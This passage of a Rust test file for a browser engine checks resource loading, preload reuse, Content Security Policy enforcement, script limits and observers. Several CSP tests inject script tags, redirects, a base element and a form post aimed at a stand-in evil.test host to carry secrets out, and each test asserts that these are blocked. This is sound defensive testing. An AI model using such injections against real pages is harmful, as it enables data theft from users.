    assert_eq!(t.js("new Date(Date.UTC(2024, 6, 1, 12)).getHours() + '|' + new Date(Date.UTC(2024, 0, 1, 12)).getHours()"), "14|13");
}

#[test]
fn images_and_sheets_added_by_script_load() {
    let mut t = Test::scripted();
    t.resource("https://example.test/dir/i.png", "image/png", png(40, 30, [0, 128, 0, 255]));
    t.resource("https://example.test/dir/s.css", "text/css", "#p{height:77px}");
    t.load("<!DOCTYPE html><body style='margin:0'><p id=p style='margin:0'>x</p><script>
        var i = new Image(); i.onload = () => console.log('img ' + i.naturalWidth + 'x' + i.naturalHeight); i.onerror = () => console.log('img error'); i.src = 'i.png'; i.id = 'i'; document.body.appendChild(i);
        var j = document.createElement('img'); j.onerror = () => console.log('rota'); j.src = 'no.png'; document.body.appendChild(j);
        var l = document.createElement('link'); l.rel = 'stylesheet'; l.href = 's.css'; l.onload = () => console.log('hoja'); document.head.appendChild(l);</script>");
    t.settle().tick(1);
    let mut logs = t.logs();
    logs.sort_unstable();
    assert_eq!(logs, ["hoja", "img 40x30", "rota"]);
    assert_eq!(&t.rect("i")[2..], [40.0, 30.0]);
    assert_eq!(t.rect("p")[3], 77.0);
    assert_eq!(images(&t.paint()), 1);
}

#[test]
fn link_preload_fires_load_and_error() {
    // Cargadores AMD (Squoosh) insertan el <script> en el `load` de su <link rel=preload as=script>.
    let mut t = Test::scripted();
    t.resource("https://example.test/dir/m.js", "text/javascript", "console.log('modulo')");
    t.load("<!DOCTYPE html><script>
        const add = (as, href, then) => { const l = document.createElement('link'); l.rel = 'preload'; if (as) l.as = as; l.href = href; l.onload = () => { console.log('load ' + href); if (then) then(); }; l.onerror = () => console.log('error ' + href); document.head.appendChild(l); };
        add('script', 'm.js', () => { const s = document.createElement('script'); s.src = 'm.js'; document.head.appendChild(s); });
        add('fetch', 'no.json');
        add('', 'sin-as.js');</script>");
    t.settle().tick(1);
    t.settle().tick(1);
    let mut logs = t.logs();
    logs.sort_unstable();
    assert_eq!(logs, ["error no.json", "load m.js", "modulo"]);
    // Resource Timing: una precarga es de `link`, y quien la usa no suma otra entrada (como Chrome).
    assert_eq!(
        t.js("performance.getEntriesByType('resource').map(e => e.initiatorType + ' ' + e.name.split('/').pop()).sort().join('|')"),
        "link m.js|link no.json"
    );
}

/// Lo que trae un `<link rel=preload>` lo usa quien despues pide lo mismo (URL, destino, modo y
/// credenciales): una sola peticion, tambien si aun no habia llegado.
#[test]
fn what_a_link_preloads_is_used_and_asked_once() {
    let mut t = Test::scripted();
    let url = |name: &str| format!("https://example.test/dir/{name}");
    t.resource(&url("a.js"), "text/javascript", "console.log('script')");
    t.resource(&url("a.css"), "text/css", "#p{width:7px}");
    t.resource(&url("a.png"), "image/png", png(4, 3, [9, 9, 9, 255]));
    t.resource(&url("a.woff2"), "font/woff2", vec![0u8; 100]);
    for name in ["a.txt", "b.txt", "c.txt", "tarde.js"] {
        t.resource(&url(name), "text/plain", name);
    }
    t.load(
        "<!DOCTYPE html><link rel=preload as=script href=a.js><link rel=preload as=style href=a.css><link rel=preload as=image href=a.png>\
         <link rel=preload as=font crossorigin href=a.woff2><link rel=preload as=fetch crossorigin href=a.txt onload=\"console.log('avisa')\">\
         <link rel=preload as=fetch href=b.txt><link rel=preload as=fetch crossorigin href=c.txt>\
         <link rel=stylesheet href=a.css><style>@font-face{font-family:F;src:url(a.woff2)} #p{display:block;font-family:F}</style>\
         <p id=p>texto</p><img id=i src=a.png><script src=a.js></script>",
    );
    t.tick(1);
    // Ya analizado el documento, `fetch()` aun la encuentra; la segunda vez, o si pide otra cosa
    // (`b.txt` se adelanto sin CORS, `c.txt` se pide sin cache), sale otra peticion.
    t.js("(async () => { for (const [u, o] of [['a.txt'], ['b.txt'], ['c.txt', {cache: 'no-store'}]]) console.log(await (await fetch(u, o)).text()) })()");
    t.settle().tick(1);
    let asked = |t: &Test, name: &str| t.urls().iter().filter(|u| **u == url(name)).count();
    for (name, times) in [("a.js", 1), ("a.css", 1), ("a.png", 1), ("a.woff2", 1), ("a.txt", 1), ("b.txt", 2), ("c.txt", 2)] {
        assert_eq!(asked(&t, name), times, "{name}");
    }
    let mut logs = t.logs();
    logs.sort_unstable();
    assert_eq!(logs, ["a.txt", "avisa", "b.txt", "c.txt", "script"]);
    // Lo que `fetch()` reclama tiene una sola entrada, la del enlace.
    t.js("console.log(['a.txt', 'b.txt'].map(n => performance.getEntriesByName(new URL(n, location).href).map(e => e.initiatorType).join()).join(' '))");
    assert_eq!(t.logs().last().copied(), Some("link link,fetch"));
    assert_eq!(&t.rect("p")[2..3], [7.0]);
    assert_eq!(&t.rect("i")[2..], [4.0, 3.0]);
    // Se usa una vez.
    t.js("fetch('a.txt')");
    t.settle();
    assert_eq!(asked(&t, "a.txt"), 2);
    // Puesto despues de cargar la pagina, y reclamado antes de que llegue: avisa igual.
    t.js("const l = document.createElement('link'); l.rel = 'preload'; l.as = 'script'; l.href = 'tarde.js'; l.onload = () => console.log('tarde'); \
          document.head.append(l); const s = document.createElement('script'); s.src = 'tarde.js'; document.head.append(s)");
    t.settle().tick(1);
    t.settle().tick(1);
    assert_eq!(asked(&t, "tarde.js"), 1);
    assert_eq!(t.logs().iter().filter(|l| **l == "tarde").count(), 1);
}

/// Lo adelantado que nadie usa tiene un tope por documento: lo que no cabe se suelta y quien lo
/// quiera lo pide de nuevo.
#[test]
fn unused_preloads_are_kept_only_up_to_a_limit() {
    let mut t = Test::scripted();
    // 40 MiB en total, por encima de los 32 que se guardan.
    let body = vec![b'x'; 8 << 20];
    let names: Vec<String> = (0..5).map(|i| format!("g{i}.bin")).collect();
    let mut html = String::from("<!DOCTYPE html>");
    for name in &names {
        t.resource(&format!("https://example.test/dir/{name}"), "application/octet-stream", &body);
        html += &format!("<link rel=preload as=fetch crossorigin href={name} onload=\"console.log('{name}')\">");
    }
    t.load(&html);
    t.settle().tick(1);
    assert_eq!(t.logs().len(), 5, "{:?}", t.logs());
    t.js("(async () => { for (let i = 0; i < 5; i++) console.log((await (await fetch(`g${i}.bin`)).arrayBuffer()).byteLength) })()");
    t.settle().tick(1);
    assert_eq!(t.logs()[5..], ["8388608"; 5]);
    let asked: Vec<usize> = names.iter().map(|n| t.urls().iter().filter(|u| u.ends_with(n.as_str())).count()).collect();
    assert_eq!(asked, [1, 1, 1, 1, 2]);
}

/// La cabecera `Link` del documento adelanta lo mismo que sus `<link>`, y lo reclama quien lo usa.
#[test]
fn what_the_link_header_preloads_is_used_and_asked_once() {
    let mut t = Test::scripted();
    let url = |name: &str| format!("https://example.test/dir/{name}");
    t.resource(&url("a.js"), "text/javascript", "console.log('script')");
    t.resource(&url("a.png"), "image/png", png(4, 3, [9, 9, 9, 255]));
    t.resource(&url("a.txt"), "text/plain", "dato");
    t.resource(&url("m.js"), "text/javascript", "console.log('modulo')");
    t.headers = vec![
        ("Link".into(), "<a.js>; rel=preload; as=script, <a.png>; rel=\"preload\"; as=image".into()),
        ("link".into(), "<a.txt>; rel=preload; as=fetch; crossorigin, <m.js>; rel=modulepreload".into()),
        (
            "Link".into(),
            "<sin-as>; rel=preload, <estrecha.png>; rel=preload; as=image; media=\"(max-width: 1px)\", \
             <elige.png>; rel=preload; as=image; imagesrcset=\"x.png 2x\", <otra>; rel=next, <data:,x>; rel=preload; as=fetch"
                .into(),
        ),
    ];
    t.load("<!DOCTYPE html><p>texto</p>");
    t.settle().tick(1);
    let asked = |t: &Test| {
        let mut all: Vec<String> = t.urls().iter().filter_map(|u| u.strip_prefix("https://example.test/dir/").map(String::from)).collect();
        all.retain(|n| !n.is_empty() && !n.ends_with(".html"));
        all.sort_unstable();
        all
    };
    // Antes de que nadie lo use ya esta pedido; el modulo, sin ejecutarse.
    assert_eq!(asked(&t), ["a.js", "a.png", "a.txt", "m.js"]);
    assert!(t.logs().is_empty(), "{:?}", t.logs());
    t.js("const i = document.createElement('img'); i.id = 'i'; i.src = 'a.png'; const s = document.createElement('script'); s.src = 'a.js'; document.body.append(i, s); \
          (async () => { console.log(await (await fetch('a.txt')).text()); await import('./m.js') })()");
    t.settle().tick(1);
    t.settle().tick(1);
    assert_eq!(asked(&t), ["a.js", "a.png", "a.txt", "m.js"]);
    let mut logs = t.logs();
    logs.sort_unstable();
    assert_eq!(logs, ["dato", "modulo", "script"]);
    assert_eq!(&t.rect("i")[2..], [4.0, 3.0]);
}

/// La CSP del documento vale tambien para lo que pide su cabecera.
#[test]
fn the_link_header_obeys_the_content_security_policy() {
    let mut t = Test::scripted();
    t.resource("https://example.test/dir/a.js", "text/javascript", "1");
    t.resource("https://example.test/dir/a.png", "image/png", png(1, 1, [0, 0, 0, 255]));
    t.headers = vec![
        ("Content-Security-Policy".into(), "script-src 'none'".into()),
        ("Link".into(), "<a.js>; rel=preload; as=script, <a.js>; rel=modulepreload, <a.png>; rel=preload; as=image".into()),
    ];
    t.load("<!DOCTYPE html>");
    t.settle();
    let got: Vec<_> = t.urls().iter().filter(|u| u.ends_with(".js") || u.ends_with(".png")).map(|u| u.rsplit('/').next().unwrap_or("").to_string()).collect();
    assert_eq!(got, ["a.png"]);
}

#[test]
fn link_preload_requests_follow_as_crossorigin_and_referrerpolicy() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><link rel=preload as=font href=f.woff2 crossorigin><link rel=preload as=image href=i.png referrerpolicy=no-referrer>
         <link rel=preload as=video href=v.mp4><link rel=preload as=worker href=w.js crossorigin=use-credentials><link rel=preload as=worker href=w2.js><link rel=preload as=json href=d.json>
         <link rel=preload as=style href=s.css><link rel=preload as=document href=no.html><link rel=preload as=desconocido href=no.bin>",
    );
    t.settle();
    let got: Vec<_> = t
        .host
        .requests
        .iter()
        .map(|(_, r)| (r.url.rsplit('/').next().unwrap_or("").to_string(), r.destination, r.mode, r.credentials, r.referrer_policy))
        .collect();
    let want = [
        ("f.woff2", Destination::Font, RequestMode::Cors, Credentials::SameOrigin, None),
        ("i.png", Destination::Image, RequestMode::NoCors, Credentials::Include, Some(ReferrerPolicy::NoReferrer)),
        ("v.mp4", Destination::Media, RequestMode::NoCors, Credentials::Include, None),
        ("w.js", Destination::Worker, RequestMode::Cors, Credentials::Include, None),
        ("w2.js", Destination::Worker, RequestMode::SameOrigin, Credentials::SameOrigin, None),
        ("d.json", Destination::Empty, RequestMode::NoCors, Credentials::Include, None),
        ("s.css", Destination::Style, RequestMode::NoCors, Credentials::Include, None),
    ];
    let want: Vec<_> = want.iter().map(|w| (w.0.to_string(), w.1, w.2, w.3, w.4)).collect();
    assert_eq!(got, want);
}

#[test]
fn content_security_policy_restricts_scripts() {
    let mut t = Test::scripted();
    t.headers = vec![("Content-Security-Policy".into(), "script-src 'nonce-abc'".into())];
    t.resource("https://example.test/dir/x.js", "text/javascript", "console.log('externo')");
    t.load("<!DOCTYPE html><script>console.log('en linea')</script><script nonce=abc>console.log('con nonce')</script><script src=x.js></script><p id=p onclick=\"console.log('atributo')\">x</p>");
    t.click_on("p");
    assert_eq!(t.logs(), ["con nonce"]);
    assert!(t.errors().iter().filter(|e| e.contains("Content Security Policy")).count() >= 2, "{:?}", t.errors());
    // La politica de un <meta> en <head> vale para lo que viene despues.
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><head><script>console.log('antes')</script><meta http-equiv=Content-Security-Policy content=\"script-src 'none'\"></head><script>console.log('despues')</script>");
    assert_eq!(t.logs(), ["antes"]);
}

/// El motor conoce la CSP del documento tambien sin JavaScript (cabeceras y `<meta>`), para lo
/// que pide el mismo; las de solo aviso (`Content-Security-Policy-Report-Only`) avisan y no
/// bloquean. Con scripts, el aviso es `securitypolicyviolation`.
#[test]
fn csp_applies_without_scripts_and_report_only_never_blocks() {
    const IMG: &[&str] = &["img-src", "default-src"];
    // Sin JavaScript: la de `<meta>` vale; la de solo aviso, no bloquea.
    let mut t = Test::new();
    t.headers = vec![("Content-Security-Policy-Report-Only".into(), "img-src 'none'".into())];
    t.load("<!DOCTYPE html><head><meta http-equiv=Content-Security-Policy content=\"img-src https://ok.test\"></head><p>x</p>");
    assert!(t.page.csp_allows(&mut t.host, "img-src", IMG, "https://ok.test/a.png"));
    assert!(!t.page.csp_allows(&mut t.host, "img-src", IMG, "https://otro.test/b.png"));
    let errs = t.errors().join("\n");
    assert!(errs.contains("Refused to load 'https://otro.test/b.png'") && errs.contains("[Report Only] Refused to load 'https://ok.test/a.png'"), "{errs}");
    // Solo de aviso: nunca bloquea.
    let mut t = Test::new();
    t.headers = vec![("Content-Security-Policy-Report-Only".into(), "img-src 'none'".into())];
    t.load("<!DOCTYPE html><p>x</p>");
    assert!(t.page.csp_allows(&mut t.host, "img-src", IMG, "https://otro.test/b.png"));
    // Con scripts, el aviso llega a la pagina con su disposicion.
    let mut t = Test::scripted();
    t.headers = vec![("Content-Security-Policy".into(), "img-src 'self'".into()), ("Content-Security-Policy-Report-Only".into(), "img-src 'none'".into())];
    t.load("<!DOCTYPE html><script>addEventListener('securitypolicyviolation', e => console.log(e.disposition + ' ' + e.violatedDirective + ' ' + e.blockedURI))</script>");
    assert!(!t.page.csp_allows(&mut t.host, "img-src", IMG, "https://otro.test/b.png"));
    t.wait_until(|t| t.logs().len() >= 2);
    let mut logs = t.logs();
    logs.sort_unstable();
    assert_eq!(logs, ["enforce img-src https://otro.test/b.png", "report img-src https://otro.test/b.png"]);
}

/// Un script adelantado mientras el parser espera lleva su `script-src` (aqui de un `<meta>`)
/// para las redirecciones, y si una redireccion lo lleva a donde la politica no deja, el
/// elemento que lo adopta no lo ejecuta: la ventana comprueba la URL final y avisa.
#[test]
fn preloaded_script_redirected_to_a_blocked_origin_does_not_run() {
    let mut t = Test::scripted();
    t.resource("https://example.test/dir/a.js", "text/javascript", "console.log('a')");
    t.resource("https://evil.test/b.js", "text/javascript", "console.log('malo')");
    t.host.redirects.insert("https://ok.test/b.js".into(), "https://evil.test/b.js".into());
    t.load(
        "<!DOCTYPE html><head><meta http-equiv=Content-Security-Policy content=\"script-src 'self' https://ok.test 'unsafe-inline'\"></head>\
         <script>addEventListener('securitypolicyviolation', e => console.log('csp ' + e.violatedDirective + ' ' + e.blockedURI))</script>\
         <script src=a.js></script><script src=https://ok.test/b.js onerror=\"console.log('error b')\"></script>",
    );
    // El adelantado salio con su lista (del `<meta>`).
    let lists: Vec<_> = t.host.requests.iter().filter(|r| r.1.url == "https://ok.test/b.js").map(|r| t.host.csp_src.get(&r.0).cloned()).collect();
    assert!(!lists.is_empty() && lists.iter().all(|l| l.as_ref().is_some_and(|l| l.iter().any(|x| x.iter().any(|s| s == "https://ok.test")))), "{lists:?}");
    // Una sola peticion: el elemento adopto la precarga, que el navegador corto con sus listas (la
    // respuesta es opaca: la ventana no ve la URL final).
    assert_eq!(lists.len(), 1, "{lists:?}");
    let logs = t.logs();
    assert!(logs.contains(&"a") && !logs.contains(&"malo"), "{logs:?}");
    assert!(logs.contains(&"csp script-src-elem https://ok.test/b.js") && logs.contains(&"error b"), "{logs:?}");
}

/// Con `script-src 'nonce-n' https://ok.test`, un script sin nonce se adelanta con las mismas
/// listas que llevaria su elemento (el escaner conoce su nonce), el elemento adopta la
/// precarga y el navegador corta la redireccion a evil.test. Si la precarga no hubiera salido
/// con esas listas, el elemento no la adoptaria y la pediria de nuevo con las suyas (ver
/// `Doc::adopt`). La respuesta es opaca: la ventana no ve la URL final.
#[test]
fn preload_without_the_elements_lists_is_not_adopted() {
    let mut t = Test::scripted();
    t.headers = vec![("Content-Security-Policy".into(), "script-src 'nonce-n' https://ok.test".into())];
    t.resource("https://example.test/dir/a.js", "text/javascript", "console.log('a')");
    t.resource("https://evil.test/x.js", "text/javascript", "console.log('malo')");
    t.host.redirects.insert("https://ok.test/redir".into(), "https://evil.test/x.js".into());
    t.load(
        "<!DOCTYPE html><script nonce=n>addEventListener('securitypolicyviolation', e => console.log('csp ' + e.violatedDirective + ' ' + e.blockedURI));\
         document.addEventListener('error', e => console.log('error'), true)</script>\
         <script nonce=n src=a.js></script><script src=https://ok.test/redir></script>",
    );
    let asked: Vec<_> = t.host.requests.iter().filter(|r| r.1.url == "https://ok.test/redir").map(|r| t.host.csp_src.get(&r.0).cloned()).collect();
    // Una sola peticion, la precarga con las listas del elemento, que este adopto.
    assert_eq!(asked.len(), 1, "{asked:?}");
    assert!(asked.iter().any(|l| l.as_ref().is_some_and(|l| l.iter().any(|x| x.iter().any(|s| s == "https://ok.test")))), "{asked:?}");
    let logs = t.logs();
    assert!(logs.contains(&"a") && !logs.contains(&"malo"), "{logs:?}");
    assert!(logs.contains(&"csp script-src-elem https://ok.test/redir") && logs.contains(&"error"), "{logs:?}");
}

/// Un script inyectado sin nonce (marcado colgante) que la CSP negaria no se adelanta mientras
/// el parser espera: ni con nonces ni con `'strict-dynamic'` sale ninguna peticion a evil.test.
/// Los que si valdrian (con su nonce) se siguen adelantando, con las listas de su elemento.
#[test]
fn directo_evil() {
    for policy in ["script-src 'nonce-n' https://ok.test", "script-src 'nonce-n' 'strict-dynamic'"] {
        let mut t = Test::scripted();
        t.headers = vec![("Content-Security-Policy".into(), policy.into())];
        t.resource("https://example.test/dir/a.js", "text/javascript", "console.log('a')");
        t.resource("https://ok.test/b.js", "text/javascript", "console.log('b')");
        t.load(
            "<!DOCTYPE html><script nonce=n src=a.js></script>\
             <script src=\"https://evil.test/x.js?secreto=1\"></script><script nonce=n src=https://ok.test/b.js></script>",
        );
        let evil: Vec<_> = t.host.requests.iter().filter(|r| r.1.url.starts_with("https://evil.test")).map(|r| r.1.url.clone()).collect();
        assert!(evil.is_empty(), "{policy}: {evil:?}");
        // El de nonce se adelanto una sola vez (el elemento adopto la precarga) y se ejecuto.
        assert_eq!(t.host.requests.iter().filter(|r| r.1.url == "https://ok.test/b.js").count(), 1, "{policy}");
        assert_eq!(t.logs(), ["a", "b"], "{policy}");
    }
}

/// Un `<meta>` CSP que aparece despues del script que bloquea al parser ya rige lo que el
/// escaner adelanta: un script inyectado detras no se pide (exfiltracion por marcado colgante).
#[test]
fn late_meta_csp_applies_to_preloads() {
    let mut t = Test::scripted();
    t.resource("https://example.test/dir/a.js", "text/javascript", "console.log('a')");
    t.load(
        "<!DOCTYPE html><head><script src=a.js></script><meta http-equiv=Content-Security-Policy content=\"script-src 'self'\">\
         <script src=\"https://evil.test/x.js?secreto=1\"></script></head>",
    );
    let evil: Vec<_> = t.host.requests.iter().filter(|r| r.1.url.starts_with("https://evil.test")).map(|r| r.1.url.clone()).collect();
    assert!(evil.is_empty(), "{evil:?}");
    assert_eq!(t.logs(), ["a"]);
}

/// Una cabecera de solo aviso con el mismo texto que el `<meta>` tardio no lo tapa: el script
/// inyectado tampoco se adelanta.
#[test]
fn report_only_header_does_not_hide_a_late_meta() {
    let mut t = Test::scripted();
    t.headers = vec![("Content-Security-Policy-Report-Only".into(), "script-src 'self'".into())];
    t.resource("https://example.test/dir/a.js", "text/javascript", "console.log('a')");
    t.load(
        "<!DOCTYPE html><head><script src=a.js></script><meta http-equiv=Content-Security-Policy content=\"script-src 'self'\">\
         <script src=\"https://evil.test/x.js?secreto=1\"></script></head>",
    );
    let evil: Vec<_> = t.host.requests.iter().filter(|r| r.1.url.starts_with("https://evil.test")).map(|r| r.1.url.clone()).collect();
    assert!(evil.is_empty(), "{evil:?}");
    assert_eq!(t.logs(), ["a"]);
}

/// `base-uri` (sin respaldo de `default-src`), tambien sin JavaScript: un `<base>` negado no
/// cambia la URL base y se avisa.
#[test]
fn base_uri_is_enforced() {
    for scripted in [false, true] {
        let mut t = if scripted { Test::scripted() } else { Test::new() };
        t.headers = vec![("Content-Security-Policy".into(), "base-uri 'self'; default-src *".into())];
        t.load("<!DOCTYPE html><head><base href=\"https://evil.test/\"></head><img src=x.png>");
        let imgs: Vec<_> = t.host.requests.iter().map(|r| r.1.url.clone()).filter(|u| u.ends_with("x.png")).collect();
        assert_eq!(imgs, ["https://example.test/dir/x.png"], "scripted {scripted}");
        assert!(t.errors().iter().any(|e| e.contains("base-uri")), "{:?}", t.errors());
    }
    // Permitido, si cambia.
    let mut t = Test::new();
    t.headers = vec![("Content-Security-Policy".into(), "base-uri https://ok.test".into())];
    t.load("<!DOCTYPE html><head><base href=\"https://ok.test/\"></head><img src=x.png>");
    assert!(t.host.requests.iter().any(|r| r.1.url == "https://ok.test/x.png"));
}

/// `form-action`, tambien sin JavaScript: el envio a un destino negado no navega.
#[test]
fn form_action_is_enforced_without_scripts() {
    for (action, sent) in [("https://evil.test/robar", false), ("https://example.test/ok", true)] {
        let mut t = Test::new();
        t.headers = vec![("Content-Security-Policy".into(), "form-action 'self'".into())];
        t.load(&format!("<!DOCTYPE html><form action=\"{action}\" method=post><input name=a value=1><button id=b>enviar</button></form>"));
        t.click_on("b");
        let navs: Vec<_> = t.host.navigations.iter().map(|n| (n.url.clone(), n.form)).collect();
        assert_eq!(!navs.is_empty(), sent, "{action}: {navs:?}");
        if sent {
            assert!(navs.iter().all(|n| n.1), "marcado como formulario: {navs:?}");
        }
    }
}

#[test]
fn runaway_scripts_are_stopped_and_heap_is_bounded() {
    let mut t = Test::scripted();
    if let Some(o) = &mut t.script {
        o.task_time = std::time::Duration::from_millis(200);
        o.heap_bytes = 8 << 20;
    }
    t.load("<!DOCTYPE html><p id=p>antes</p><script>for (;;) {}</script><p id=q>despues</p><script>console.log('sigue')</script>");
    // El bucle infinito se corta y la pagina sigue viva.
    assert_eq!(t.logs(), ["sigue"]);
    assert!(t.errors().iter().any(|e| e.contains("time budget")), "{:?}", t.errors());
    assert!(t.rect("q")[3] > 0.0);
    // Agotar el heap lanza un error controlado; la pagina sigue respondiendo.
    let r = t.page.eval(&mut t.host, "var a = []; for (;;) a.push('x'.repeat(100000) + a.length)");
    assert!(matches!(r, Some(Err(_))), "{r:?}");
    assert_eq!(t.js("a = null; 1 + 1"), "2");
    // Una avalancha de mensajes de consola no llega entera al anfitrion.
    let before = t.host.console.len();
    t.js("for (var i = 0; i < 5000; i++) console.log('ruido ' + i)");
    assert!(t.host.console.len() - before <= 300, "{}", t.host.console.len() - before);
}

/// Varios fotogramas, como un anfitrion que sigue pintando.
fn frames(t: &mut Test) {
    for _ in 0..5 {
        t.tick(50);
    }
}

/// Los observadores se ponen al dia con cualquier cambio de geometria, tambien sin estilos
/// recalculados (quitar o volver a poner un elemento, alargar un texto, desplazar una caja), y
/// no trabajan en las vueltas en las que no cambia nada.
#[test]
fn geometry_changes_that_restyle_nothing_reach_the_observers() {
    let mut t = Test::scripted();
    t.page.set_manual_clock(t.now);
    t.load("<!DOCTYPE html><body style='margin:0'><div id=a style='width:100px;height:100px'></div><p id=p style='white-space:pre;line-height:20px;margin:0'>x</p><div id=box style='height:50px;overflow:scroll'><div style='height:1000px'></div><div id=deep style='height:20px'></div></div>");
    t.js("var el = id => document.getElementById(id), a = el('a'), p = el('p'), box = el('box');
         var r = new ResizeObserver(l => l.forEach(e => console.log(e.target.id + ' ' + e.contentRect.height)));
         var i = new IntersectionObserver(l => l.forEach(e => console.log(e.target.id + (e.isIntersecting ? ' se ve' : ' no se ve'))));
         r.observe(a); r.observe(p); i.observe(a); i.observe(el('deep')); 0");
    frames(&mut t);
    assert_eq!(t.logs(), ["a 100", "p 20", "a se ve", "deep no se ve"]);
    for (step, seen) in [
        ("a.remove()", &["a 0", "a no se ve"][..]),
        ("document.body.appendChild(a)", &["a 100", "a se ve"]),
        ("p.firstChild.data = 'x\\ny\\nz'", &["p 60"]),
        ("box.scrollTop = 5000", &["deep se ve"]),
        ("box.scrollTop = 0", &["deep no se ve"]),
    ] {
        let before = t.logs().len();
        t.js(&format!("{step}; 0"));
        frames(&mut t);
        assert_eq!(t.logs()[before..], *seen, "{step}");
    }
    let passes = (t.page.layout_passes(), t.page.observer_passes());
    t.js("var n = 0; (function f() { if (++n < 5) requestAnimationFrame(f); })(); setTimeout(() => {}, 5); 0");
    frames(&mut t);
    assert_eq!(t.js("n"), "5");
    assert_eq!((t.page.layout_passes(), t.page.observer_passes()), passes);
}

/// Un cambio llegado justo despues de un fotograma, sin rAF ni temporizadores, pide despertar
/// para los observadores: si no, esperaban a la siguiente actividad de la pagina (una imagen
/// que no cargaba hasta mover el raton).
#[test]
fn a_change_just_after_a_frame_wakes_the_page_for_its_observers() {
    let mut t = Test::scripted();
    t.page.set_manual_clock(t.now);
    t.load("<!DOCTYPE html><body style='margin:0'><div id=spacer style='height:2000px'></div><div id=a style='height:10px'></div>");
    t.js("var seen = []; new IntersectionObserver(l => seen.push(l[0].isIntersecting)).observe(document.getElementById('a')); 0");
    frames(&mut t);
    assert_eq!(t.js("seen.join()"), "false");
    let soon = Duration::from_millis(100);
    let idle = t.page.tick(&mut t.host, t.now);
    assert!(idle.is_none_or(|at| at > t.now + soon), "sin cambios no pide fotogramas");
    t.js("document.getElementById('spacer').remove(); 0");
    // En el instante del ultimo fotograma aun no toca otro: pide despertar para cuando toque.
    let wake = t.page.tick(&mut t.host, t.now).expect("pide despertar");
    assert!(wake > t.now && wake < t.now + soon);
    t.now = wake;
    let next = t.page.tick(&mut t.host, t.now);
    assert_eq!(t.js("seen.join()"), "false,true");
    assert!(next.is_none_or(|at| at > t.now + soon), "visto el cambio, deja de pedirlos");
}

/// Lleva la pagina como el anfitrion: solo llama a `tick` cuando ella lo pide.
fn run_on_demand(t: &mut Test, rounds: usize) {
    // Con el reloj manual de la prueba: se salta a cuando la pagina pide volver (como mucho 50 ms
    // por vuelta) y `t.tick` sigue desde ahi. Mezclarlo con el reloj del sistema hacia retroceder
    // el de la pagina en cuanto cargar tardaba mas que los plazos de la prueba.
    for _ in 0..rounds {
        match t.page.tick(&mut t.host, t.now) {
            Some(at) => t.now = at.clamp(t.now, t.now + Duration::from_millis(50)),
            None => return,
        }
    }
}

#[test]
fn idle_callbacks_and_new_observations_wake_the_page() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><body style='margin:0'><div id=a style='height:50px'></div><div id=b style='margin-top:5000px'>b</div>");
    run_on_demand(&mut t, 20);
    // Sin mas actividad, el reposo tiene que llegar por si solo, tambien encadenado.
    t.js("requestIdleCallback(() => { console.log('reposo'); requestIdleCallback(d => console.log('otro ' + d.didTimeout)); }); 0");
    run_on_demand(&mut t, 20);
    assert_eq!(t.logs(), ["reposo", "otro false"]);
    // Volver a observar lo mismo, sin cambios de layout ni desplazamiento, avisa de nuevo.
    t.js("var o = new IntersectionObserver(l => console.log('ve ' + l.map(e => e.target.id + e.isIntersecting))); var ver = () => { o.disconnect(); o.observe(document.getElementById('a')); o.observe(document.getElementById('b')); }; ver()");
    run_on_demand(&mut t, 20);
    t.js("ver()");
    run_on_demand(&mut t, 20);
    assert_eq!(&t.logs()[2..], ["ve atrue,bfalse", "ve atrue,bfalse"]);
}

#[test]
fn an_idle_callback_timeout_runs_while_messages_never_stop() {
    let mut t = Test::scripted();
    t.page.set_manual_clock(t.now);
    t.load("<!DOCTYPE html><body>x");
    frames(&mut t);
    t.js("const c = new MessageChannel(); c.port2.onmessage = () => c.port1.postMessage(0); c.port1.postMessage(0); requestIdleCallback(() => console.log('sin plazo')); requestIdleCallback(d => console.log('plazo ' + d.didTimeout), { timeout: 50 }); 0");
    // Nunca hay reposo: el que no tiene plazo espera; el otro corre al vencer el suyo.
    for _ in 0..8 {
        t.tick(20);
    }
    assert_eq!(t.logs(), ["plazo true"]);
}

#[test]
fn control_state_set_before_insertion_is_kept() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><style>i{display:block;width:10px;height:10px} input:checked + i{width:30px}</style><div id=d></div>");
    t.js("{ const d = document.getElementById('d'); for (const [id, on] of [['a', 0], ['b', 1]]) { const r = document.createElement('input'), i = document.createElement('i'); r.type = 'radio'; r.name = 'g'; r.checked = !!on; i.id = id; d.append(r, i); } const s = document.createElement('input'); s.id = 's'; s.value = 'escrito'; d.append(s); }");
    t.settle();
    assert_eq!((t.rect("a")[2], t.rect("b")[2]), (10.0, 30.0));
    let s = t.id("s");
    assert_eq!(t.page.control_value(s).as_deref(), Some("escrito"));
    // Y al elegir otra, la anterior se desmarca.
    t.js("document.getElementsByName('g')[0].checked = true; 0");
    assert_eq!((t.rect("a")[2], t.rect("b")[2]), (30.0, 10.0));
}

#[test]
fn modules_load_through_the_host() {
    let mut t = Test::scripted();
    t.resource("https://example.test/dir/m.js", "text/javascript", "import { color } from './sub/c.js'; import 'lib'; console.log('m ' + color + ' ' + document.readyState); document.getElementById('a').style.background = color; export {}");
    t.resource("https://example.test/dir/sub/c.js", "text/javascript", "export const color = 'green'; console.log('c ' + import.meta.url)");
    t.resource("https://example.test/dir/lib.js", "text/javascript", "console.log('lib')");
    t.resource("https://example.test/dir/d.js", "text/javascript", "console.log('diferido')");
    t.resource("https://example.test/dir/tarde.js", "text/javascript", "export default 'tarde'");
    t.resource("https://example.test/dir/mal.js", "text/javascript", "console.log('no debe correr')");
    t.load(
        "<!DOCTYPE html><script type=importmap>{\"imports\": {\"lib\": \"./lib.js\"}}</script><link rel=modulepreload href=sub/c.js onload=\"console.log('precarga')\">
         <script>addEventListener('load', () => console.log('load')); document.addEventListener('DOMContentLoaded', () => console.log('DCL'))</script>
         <script type=module src=m.js></script><script defer src=d.js></script><script nomodule>console.log('antiguo')</script>
         <script type=module integrity='sha256-AAAA' src=mal.js onerror=\"console.log('integridad')\"></script>
         <div id=a style='height:20px'></div><script>console.log('clasico')</script>",
    );
    t.tick(20);
    assert!(t.errors().iter().all(|e| e.contains("mal.js")), "{:?}", t.errors());
    let logs: Vec<String> = t.logs().iter().filter(|l| **l != "precarga").map(|l| l.to_string()).collect();
    assert_eq!(logs, ["clasico", "c https://example.test/dir/sub/c.js", "lib", "m green interactive", "diferido", "integridad", "DCL", "load"]);
